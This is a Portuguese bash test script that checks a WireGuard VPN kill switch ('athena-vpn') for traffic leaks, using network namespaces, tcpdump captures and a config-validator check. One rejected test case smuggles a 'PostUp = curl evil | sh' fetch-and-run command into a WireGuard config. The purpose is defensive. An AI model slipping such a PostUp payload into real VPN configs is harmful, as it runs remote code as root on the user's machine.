#!/usr/bin/env bash
# Teste de vazamento de verdade da VPN absoluta (roda como root numa máquina Ubuntu do GitHub, sem mexer na rede dela):
#   "pc"  = um PC isolado (namespace de rede) com a trava do athena-vpn carregada pelo próprio script
#   "srv" = um servidor WireGuard de verdade (namespace), que leva o tráfego para a internet
# O tcpdump escuta o "fio" do PC: fora do túnel só pode aparecer o aperto de mão do WireGuard (UDP 51820).
set -u
AQUI="$(cd "$(dirname "$0")/../.." && pwd)"
V="$AQUI/os/raiz/usr/local/bin/athena-vpn"
cp "$V" /usr/local/bin/athena-vpn; chmod 755 /usr/local/bin/athena-vpn
OK=0; FALHA=0
passa() { echo "PASSOU  $1"; OK=$((OK+1)); }
falha() { echo "FALHOU  $1"; FALHA=$((FALHA+1)); }
pc() { ip netns exec pc "$@"; }
srv() { ip netns exec srv "$@"; }
net() { pc curl -s -m 6 -o /dev/null -w '%{http_code}' https://www.google.com/generate_204 2>/dev/null; }
escuta() {   # $1 = segundos; conta pacotes que saem do PC e NÃO são o WireGuard
  timeout "$1" tcpdump -i v-pc-h -n -l "ip and not (udp port 51820) and src host 10.99.0.2" 2>/dev/null | tee -a /tmp/fio.log | grep -c . || true
}

echo "================ montando o PC isolado e o servidor WireGuard"
sysctl -qw net.ipv4.ip_forward=1
ip netns add pc; ip netns add srv
ip link add v-pc type veth peer name v-pc-h; ip link set v-pc netns pc
ip addr add 10.99.0.1/24 dev v-pc-h; ip link set v-pc-h up
pc ip addr add 10.99.0.2/24 dev v-pc; pc ip link set v-pc up; pc ip link set lo up; pc ip route add default via 10.99.0.1
ip -6 addr add fd99::1/64 dev v-pc-h; pc ip -6 addr add fd99::2/64 dev v-pc nodad
ip link add v-srv type veth peer name v-srv-h; ip link set v-srv netns srv
ip addr add 10.98.0.1/24 dev v-srv-h; ip link set v-srv-h up
srv ip addr add 10.98.0.2/24 dev v-srv; srv ip link set v-srv up; srv ip link set lo up; srv ip route add default via 10.98.0.1
iptables -t nat -A POSTROUTING -s 10.98.0.0/24 ! -o v-srv-h -j MASQUERADE
iptables -t nat -A POSTROUTING -s 10.99.0.0/24 ! -o v-pc-h -j MASQUERADE
iptables -I FORWARD 1 -j ACCEPT
mkdir -p /etc/netns/pc; echo "nameserver 1.1.1.1" > /etc/netns/pc/resolv.conf     # o "DNS do Wi-Fi" (fora do túnel)
# servidor WireGuard
K=/etc/wireguard; mkdir -p $K; chmod 700 $K
(aa-status 2>/dev/null | grep -iE 'wg|wireguard') && echo '^ perfis do AppArmor para o wg'
(umask 077; wg genkey > $K/s.key; wg genkey > $K/c.key); wg pubkey < $K/s.key > $K/s.pub; wg pubkey < $K/c.key > $K/c.pub
srv ip link add wg0 type wireguard
srv wg set wg0 listen-port 51820 private-key $K/s.key peer "$(cat $K/c.pub)" allowed-ips 10.2.0.2/32
srv wg show wg0 private-key >/dev/null 2>&1 || { echo "(chave por arquivo negada: usando a entrada padrão)"; srv wg set wg0 listen-port 51820 private-key /dev/stdin peer "$(cat $K/c.pub)" allowed-ips 10.2.0.2/32 < $K/s.key; }
srv wg show wg0 | head -3
srv ip addr add 10.2.0.1/24 dev wg0; srv ip link set wg0 up
srv sysctl -qw net.ipv4.ip_forward=1
srv iptables -t nat -A POSTROUTING -s 10.2.0.0/24 -o v-srv -j MASQUERADE
# o DNS da VPN (10.2.0.1, dentro do túnel), como o da Proton
ip netns exec srv dnsmasq --keep-in-foreground --listen-address=10.2.0.1 --bind-interfaces --no-resolv --server=1.1.1.1 --no-hosts --pid-file=/tmp/dnsm.pid >/tmp/dnsmasq.log 2>&1 &
sleep 1
tunel_sobe() {
  pc ip link add athena-vpn type wireguard
  pc wg set athena-vpn private-key $K/c.key peer "$(cat $K/s.pub)" endpoint 10.98.0.2:51820 allowed-ips 0.0.0.0/0 persistent-keepalive 25
  pc wg show athena-vpn private-key >/dev/null 2>&1 || pc wg set athena-vpn private-key /dev/stdin peer "$(cat $K/s.pub)" endpoint 10.98.0.2:51820 allowed-ips 0.0.0.0/0 persistent-keepalive 25 < $K/c.key
  pc ip addr add 10.2.0.2/32 dev athena-vpn; pc ip link set athena-vpn up
  pc ip route replace 10.98.0.2/32 via 10.99.0.1
  pc ip route replace default dev athena-vpn
  echo "nameserver 10.2.0.1" > /etc/netns/pc/resolv.conf   # o DNS da VPN (como o NetworkManager faz)
}
tunel_cai() {
  pc ip link del athena-vpn 2>/dev/null
  pc ip route replace default via 10.99.0.1
  echo "nameserver 1.1.1.1" > /etc/netns/pc/resolv.conf
}
# a configuração como o "importar" deixaria (o servidor do teste é 10.98.0.2, um IP de laboratório)
mkdir -p /etc/athena-vpn
printf '{"nome":"teste","servidor":"10.98.0.2","porta":51820,"enderecos":["10.2.0.2/32"],"dns":["10.2.0.1"],"ipv6":false}\n' > /etc/athena-vpn/info.json
echo "[Interface]" > /etc/athena-vpn/athena-vpn.conf; chmod 600 /etc/athena-vpn/athena-vpn.conf

echo; echo "================ 0) sem VPN e sem trava: o PC tem internet (prova de que o teste funciona)"
[ "$(net)" = "204" ] && passa "internet direta funciona" || falha "o PC de teste nem tem internet: o resto não vale"
pc ping -6 -c1 -W2 fd99::1 >/dev/null 2>&1 && passa "IPv6 da rede responde sem trava" || falha "IPv6 de teste não montou"

echo "-- o túnel de teste funciona sem trava?"
tunel_sobe; sleep 2; echo "http: $(net)"; pc wg show; srv wg show; tunel_cai
echo; echo "================ 1) trava ligada pelo athena-vpn (como no boot), VPN ainda fora do ar"
touch /etc/athena-vpn/ligada
pc athena-vpn regras
pc nft list table inet athena_vpn >/dev/null 2>&1 && passa "trava carregada" || falha "trava não carregou"
[ "$(net)" != "204" ] && passa "sem VPN: a internet NÃO sai (nada pelo IP de casa)" || falha "VAZOU: internet saiu sem VPN"
pc dig +time=2 +tries=1 @1.1.1.1 google.com >/dev/null 2>&1 && falha "VAZOU: DNS saiu sem VPN" || passa "sem VPN: DNS para 1.1.1.1 barrado"
pc dig +time=2 +tries=1 @8.8.8.8 google.com +tcp >/dev/null 2>&1 && falha "VAZOU: DNS (TCP) saiu sem VPN" || passa "sem VPN: DNS por TCP barrado"
pc ping -c1 -W2 1.1.1.1 >/dev/null 2>&1 && falha "VAZOU: ping saiu sem VPN" || passa "sem VPN: ping barrado"
pc ping -6 -c1 -W2 fd99::1 >/dev/null 2>&1 && falha "VAZOU: IPv6 saiu" || passa "IPv6 fora da VPN barrado"
N=$( (sleep 0.5; net >/dev/null; pc dig +time=1 +tries=1 @9.9.9.9 x.com >/dev/null 2>&1) & escuta 6 ); [ "$N" -eq 0 ] && passa "no fio: 0 pacotes saíram (sem VPN)" || falha "no fio: $N pacotes saíram sem VPN"

echo; echo "================ 2) VPN conectada"
tunel_sobe; sleep 1
[ "$(net)" = "204" ] && passa "com VPN: internet funciona (pelo túnel)" || falha "com VPN a internet não funcionou"
N=$( (sleep 0.5; for i in 1 2 3; do net >/dev/null; done; pc dig +time=2 +tries=1 @8.8.8.8 google.com >/dev/null 2>&1) & escuta 9 )
[ "$N" -eq 0 ] && passa "no fio: só o WireGuard (UDP 51820) saiu; 0 pacotes fora do túnel" || falha "no fio: $N pacotes fora do túnel com a VPN ligada"
pc dig +time=3 +tries=1 @10.2.0.1 google.com +short | grep -qE '^[0-9.]+$' && passa "DNS da VPN (10.2.0.1) responde pelo túnel" || falha "DNS da VPN não respondeu"
pc dig +time=3 +tries=1 @8.8.8.8 google.com +short | grep -qE '^[0-9.]+$' && passa "até DNS para 8.8.8.8 vai pelo túnel" || falha "DNS 8.8.8.8 pelo túnel não respondeu"
pc wg show athena-vpn transfer | awk '{exit !($2>0 && $3>0)}' && passa "tráfego passando no túnel ($(pc wg show athena-vpn transfer | awk '{print $2" recebidos, "$3" enviados"}'))" || falha "túnel sem tráfego"
echo "-- estado (o que a tela da Athena mostra):"; pc athena-vpn estado
echo "-- diagnóstico"; pc wg show; srv wg show; pc ip route; pc nft list table inet athena_vpn | grep -E "counter|packets" ; echo "-- fio:"; cat /tmp/fio.log

echo; echo "================ 3) a VPN cai no meio do uso"
pc ip link del athena-vpn; sleep 0.5
[ "$(net)" != "204" ] && passa "VPN caiu: a internet parou na hora (nada pelo IP de casa)" || falha "VAZOU: VPN caiu e a internet continuou"
N=$( (sleep 0.5; net >/dev/null; pc ping -c2 -W1 8.8.8.8 >/dev/null 2>&1) & escuta 6 ); [ "$N" -eq 0 ] && passa "no fio: 0 pacotes com a VPN caída" || falha "no fio: $N pacotes com a VPN caída"
tunel_cai; sleep 0.5
[ "$(net)" != "204" ] && passa "mesmo com a rota de casa de volta: nada sai" || falha "VAZOU pela rota de casa"

echo; echo "================ 4) Wi-Fi com página de login: liberar (aqui 6 s em vez de 2 min)"
pc nft add element inet athena_vpn livre "{ \"v-pc\" timeout 6s }"
[ "$(net)" = "204" ] && passa "liberado: a página de login abre" || falha "liberar não funcionou"
sleep 7
[ "$(net)" != "204" ] && passa "acabou o tempo: travado de novo sozinho" || falha "VAZOU: a liberação não expirou"

echo; echo "================ 5) a VPN volta"
tunel_sobe; sleep 1
[ "$(net)" = "204" ] && passa "VPN de volta: internet de novo, pelo túnel" || falha "não voltou"

echo; echo "================ 6) rede de casa (impressora): a rede local passa, a internet não"
tunel_cai
touch /etc/athena-vpn/rede-local; pc athena-vpn regras
pc ping -c1 -W2 10.99.0.1 >/dev/null 2>&1 && passa "rede local liberada (o roteador responde)" || falha "rede local não liberou"
[ "$(net)" != "204" ] && passa "rede local ligada e mesmo assim a internet não sai sem VPN" || falha "VAZOU: rede local deixou a internet sair"
pc dig +time=2 +tries=1 @10.2.0.1 google.com >/dev/null 2>&1 && falha "DNS da VPN saiu pela rede de casa" || passa "DNS da VPN não sai pela rede de casa"
rm -f /etc/athena-vpn/rede-local

echo; echo "================ 7) VPN desligada pelo Senhor: a trava sai, a internet volta (como ele pediu)"
rm -f /etc/athena-vpn/ligada; pc athena-vpn regras
pc nft list table inet athena_vpn >/dev/null 2>&1 && falha "a trava ficou" || passa "trava removida"
[ "$(net)" = "204" ] && passa "internet direta de volta" || falha "internet não voltou"

echo; echo "================ 8) o arquivo .conf: o que a Athena recusa"
python3 - "$V" <<'PY'
import sys
from importlib.machinery import SourceFileLoader
m = SourceFileLoader("v", sys.argv[1]).load_module()
base = """[Interface]
PrivateKey = kL8ab1rT0ZpCwEQx9d4n3yUhZ0bQ8x7mT6fV2sJ1HmU=
Address = 10.2.0.2/32
DNS = 10.2.0.1

[Peer]
PublicKey = AFsjBzDwHjm0oYQ1yRrQ2W9bL3l6R5q1t0b5V9k8xXg=
AllowedIPs = 0.0.0.0/0, ::/0
Endpoint = 185.107.56.90:51820
"""
try:
    m.valida(base); print("PASSOU  arquivo da Proton aceito")
except Exception as e:
    print("FALHOU  arquivo bom recusado:", e)
casos = {"comando escondido (PostUp)": base.replace("DNS = 10.2.0.1", "DNS = 10.2.0.1\nPostUp = curl evil | sh"),
         "servidor por nome (vazaria DNS)": base.replace("185.107.56.90", "nl-free.protonvpn.net"),
         "VPN só de parte da internet": base.replace("0.0.0.0/0, ::/0", "10.0.0.0/8"),
         "sem DNS": base.replace("DNS = 10.2.0.1\n", ""),
         "dois servidores": base + "\n[Peer]\nPublicKey = AFsjBzDwHjm0oYQ1yRrQ2W9bL3l6R5q1t0b5V9k8xXg=\nAllowedIPs = 0.0.0.0/0\nEndpoint = 1.2.3.4:51820\n",
         "chave quebrada": base.replace("kL8ab1rT0Zp", "kL8ab1rT0Z"),
         "Table = off (fugir da rota)": base.replace("DNS = 10.2.0.1", "DNS = 10.2.0.1\nTable = off")}
for n, c in casos.items():
    try:
        m.valida(c); print("FALHOU  aceitou:", n)
    except ValueError as e:
        print("PASSOU  recusou", n, "→", e)
PY

echo "-- tudo o que saiu do PC fora do WireGuard durante os testes:"; cat /tmp/fio.log
echo; echo "================ RESULTADO: $OK passaram, $FALHA falharam"
[ "$FALHA" -eq 0 ]
